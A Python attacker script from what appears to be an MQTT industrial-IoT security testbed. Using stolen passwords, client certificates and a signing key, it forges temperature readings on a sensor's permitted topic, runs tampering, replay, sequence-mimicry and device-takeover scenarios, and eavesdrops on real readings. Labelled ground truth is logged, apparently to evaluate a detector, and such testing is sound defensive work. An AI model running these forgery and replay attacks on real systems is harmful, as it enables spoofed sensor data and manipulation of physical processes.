"""Attacker for direction A: forged temperature readings on the sensor's own, ACL-allowed topic.

The attacker never breaks an ACL rule. It publishes to factory/machine1/temperature, which the
`sensor` account is allowed to write, and relies on the fact that the ACL only checks the
account, not where the data really came from.

Loot, by scenario (mounted under /loot, passwords from .env):
  pw_only_tls, pw_only_plain  sensor password only
  pw_monitor_cert             sensor password + monitor's client cert/key (and monitor password,
                              from the same compromised operator workstation)
  sensor_cert_*               + sensor's client cert/key (e.g. copied from a gateway),
                              but not the sensor's signing key
  full_compromise             + sensor's signing key, naive: own seq counter far from the sensor's
  full_compromise_mimic       + sensor's signing key, careful: copies the sensor's current seq
                              (seen by eavesdropping) and sends next to the still-running sensor
  device_takeover             the device itself is owned: the real sensor is silenced (the run
                              script pauses it) and the attacker continues its seq at 1 Hz,
                              reading the counter from the device's memory (/out/sensor_state.json).
                              Run separately with ATTACK_SET=takeover. Residual risk.

The monitor credentials are also used to eavesdrop on real readings, which feeds the
tampered and replay scenarios.

Ground truth: /out/a_attack_truth.jsonl. The controller never reads it.
"""
import base64
import json
import os
import ssl
import threading
import time
import uuid

import paho.mqtt.client as mqtt

from common import BROKER, CA_FILE, TOPIC_TEMP

OUT = "/out/a_attack_truth.jsonl"
LOOT = "/loot"
PER_SCENARIO = 10
PAUSE_S = 0.4
CONNECT_WAIT_S = 4.0
QUARANTINE_CLEAR_S = 20.0  # > behavior.QUARANTINE_S, so one scenario's quarantine does not cover the next
ATTACK_SET = os.environ.get("ATTACK_SET", "main")

SENSOR_PW = os.environ["SENSOR_PW"]
MONITOR_PW = os.environ["MONITOR_PW"]
MONITOR_CERT = (f"{LOOT}/monitor.crt", f"{LOOT}/monitor.key")
SENSOR_CERT = (f"{LOOT}/sensor.crt", f"{LOOT}/sensor.key")
SIGN_KEY = f"{LOOT}/sensor_sign.key"

captured = []
captured_lock = threading.Lock()
attack_seq = 900000  # well away from the real sensor's seq, so nonces never collide by accident


def open_client(name, user, password, port=8883, tls=True, cert=None):
    """Connect and wait for CONNACK. Returns (client or None, status string)."""
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                         client_id=f"atk-{name}-{uuid.uuid4().hex[:6]}")
    client.username_pw_set(user, password)
    done, result = threading.Event(), {}

    def on_connect(c, u, flags, rc, props):
        result["rc"] = str(rc)
        done.set()

    def on_disconnect(c, u, flags, rc, props):
        result.setdefault("rc", f"disconnected: {rc}")
        done.set()

    client.on_connect = on_connect
    client.on_disconnect = on_disconnect
    try:
        if tls:
            client.tls_set(ca_certs=CA_FILE, certfile=cert[0] if cert else None,
                           keyfile=cert[1] if cert else None)
        client.connect(BROKER, port, keepalive=30)
    except (OSError, ssl.SSLError) as exc:
        return None, f"connect_error: {type(exc).__name__}"
    client.loop_start()
    if not done.wait(CONNECT_WAIT_S):
        client.loop_stop()
        return None, "no_connack"
    if result["rc"] != "Success":
        client.loop_stop()
        return None, f"refused: {result['rc']}"
    return client, "connected"


def forged(scenario, value=45.0):
    global attack_seq
    attack_seq += 1
    return {"id": f"atk-{scenario}-{uuid.uuid4().hex[:8]}", "value": value,
            "seq": attack_seq, "ts": int(time.time())}


def record(scenario, msg_id, payload, conn, **extra):
    with open(OUT, "a") as f:
        f.write(json.dumps({"t": time.time(), "id": msg_id, "label": "malicious",
                            "scenario": scenario, "raw": payload, "conn": conn, **extra}) + "\n")


def run(scenario, connect_args, make_messages, pause=PAUSE_S):
    """Connect as described, then send the messages (an iterable of (id, payload, extra))."""
    client, conn = open_client(scenario, **connect_args)
    count = 0
    for msg_id, payload, extra in make_messages():
        if client is not None:
            client.publish(TOPIC_TEMP, payload, qos=1)
        record(scenario, msg_id, payload, conn, **extra)
        count += 1
        time.sleep(pause)
    if client is not None:
        client.disconnect()
        client.loop_stop()
    print(f"{scenario:24s} {conn:40s} sent={count if client else 0}/{count}", flush=True)


def plain_forgeries(scenario, sign_with=None, bad_sig=False):
    def make():
        out = []
        for i in range(PER_SCENARIO):
            msg = forged(scenario, 45.0 + i * 0.5)
            if sign_with is not None:
                from signing import sign
                msg = sign(msg, sign_with)
            elif bad_sig:
                msg["sig"] = base64.b64encode(os.urandom(64)).decode()
            out.append((msg["id"], json.dumps(msg), {}))
        return out
    return make


def tampered():
    """Take real signed readings, keep their signature, change value and id."""
    with captured_lock:
        source = list(captured[:PER_SCENARIO])
    out = []
    for i, orig in enumerate(source):
        msg = dict(orig)
        msg["id"] = f"atk-sensor_cert_tampered-{uuid.uuid4().hex[:8]}"
        msg["value"] = 45.0 + i * 0.5
        out.append((msg["id"], json.dumps(msg), {"tampered_from": orig.get("id")}))
    return out


def replays():
    """Re-send the most recent real readings byte for byte. Same id as the original."""
    with captured_lock:
        source = list(captured[-PER_SCENARIO:])
    return [(orig["id"], json.dumps(orig), {"replay_of": orig["id"]}) for orig in source]


def mimic(sign_key):
    """Signed forgeries whose seq follows the real sensor's latest seq, to look continuous."""
    from signing import sign

    def make():
        last_sent = 0
        for i in range(PER_SCENARIO):
            with captured_lock:
                latest = max((m.get("seq", 0) for m in captured), default=0)
            seq = max(latest, last_sent) + 1
            last_sent = seq
            msg = sign({"id": f"atk-full_compromise_mimic-{uuid.uuid4().hex[:8]}",
                        "value": 45.0 + i * 0.5, "seq": seq, "ts": int(time.time())}, sign_key)
            yield msg["id"], json.dumps(msg), {}
    return make


def takeover(sign_key):
    """The real sensor is silenced; continue its counter at its normal rate."""
    from signing import sign

    def make():
        with open("/out/sensor_state.json") as f:
            seq = json.load(f)["seq"]
        for i in range(PER_SCENARIO):
            seq += 1
            msg = sign({"id": f"atk-device_takeover-{uuid.uuid4().hex[:8]}",
                        "value": 45.0 + i * 0.5, "seq": seq, "ts": int(time.time())}, sign_key)
            yield msg["id"], json.dumps(msg), {}
    return make


def start_eavesdropper():
    """Subscribe with the monitor's stolen credentials to collect real readings."""
    client, conn = open_client("eavesdrop", "monitor", MONITOR_PW, cert=MONITOR_CERT)
    if client is None:
        print(f"eavesdropper: {conn}", flush=True)
        return None

    def on_message(c, u, message):
        try:
            msg = json.loads(message.payload)
        except ValueError:
            return
        if isinstance(msg, dict) and str(msg.get("id", "")).startswith("benign-"):
            with captured_lock:
                captured.append(msg)

    client.on_message = on_message
    client.subscribe(TOPIC_TEMP, qos=0)
    return client


def main():
    from signing import load_private
    sign_key = load_private(SIGN_KEY)  # used only by the signing-key scenarios
    sensor_pw = {"user": "sensor", "password": SENSOR_PW}
    with_sensor_cert = dict(**sensor_pw, cert=SENSOR_CERT)

    if ATTACK_SET == "takeover":
        print("attacker_a: device takeover (real sensor silenced)", flush=True)
        run("device_takeover", with_sensor_cert, takeover(sign_key), pause=1.0)
        time.sleep(1.0)
        return

    print("attacker_a: forged readings on the sensor topic", flush=True)
    eavesdropper = start_eavesdropper()
    run("pw_only_tls", dict(**sensor_pw), plain_forgeries("pw_only_tls"))
    run("pw_only_plain", dict(**sensor_pw, port=1883, tls=False), plain_forgeries("pw_only_plain"))
    run("pw_monitor_cert", dict(**sensor_pw, cert=MONITOR_CERT), plain_forgeries("pw_monitor_cert"))
    run("sensor_cert_unsigned", with_sensor_cert, plain_forgeries("sensor_cert_unsigned"))
    run("sensor_cert_bad_sig", with_sensor_cert, plain_forgeries("sensor_cert_bad_sig", bad_sig=True))
    run("sensor_cert_tampered", with_sensor_cert, tampered)
    run("sensor_cert_replay", with_sensor_cert, replays)
    run("full_compromise", with_sensor_cert, plain_forgeries("full_compromise", sign_with=sign_key))
    time.sleep(QUARANTINE_CLEAR_S)
    run("full_compromise_mimic", with_sensor_cert, mimic(sign_key))

    print(f"eavesdropped real readings: {len(captured)}", flush=True)
    if eavesdropper is not None:
        eavesdropper.disconnect()
        eavesdropper.loop_stop()
    time.sleep(1.0)


if __name__ == "__main__":
    main()
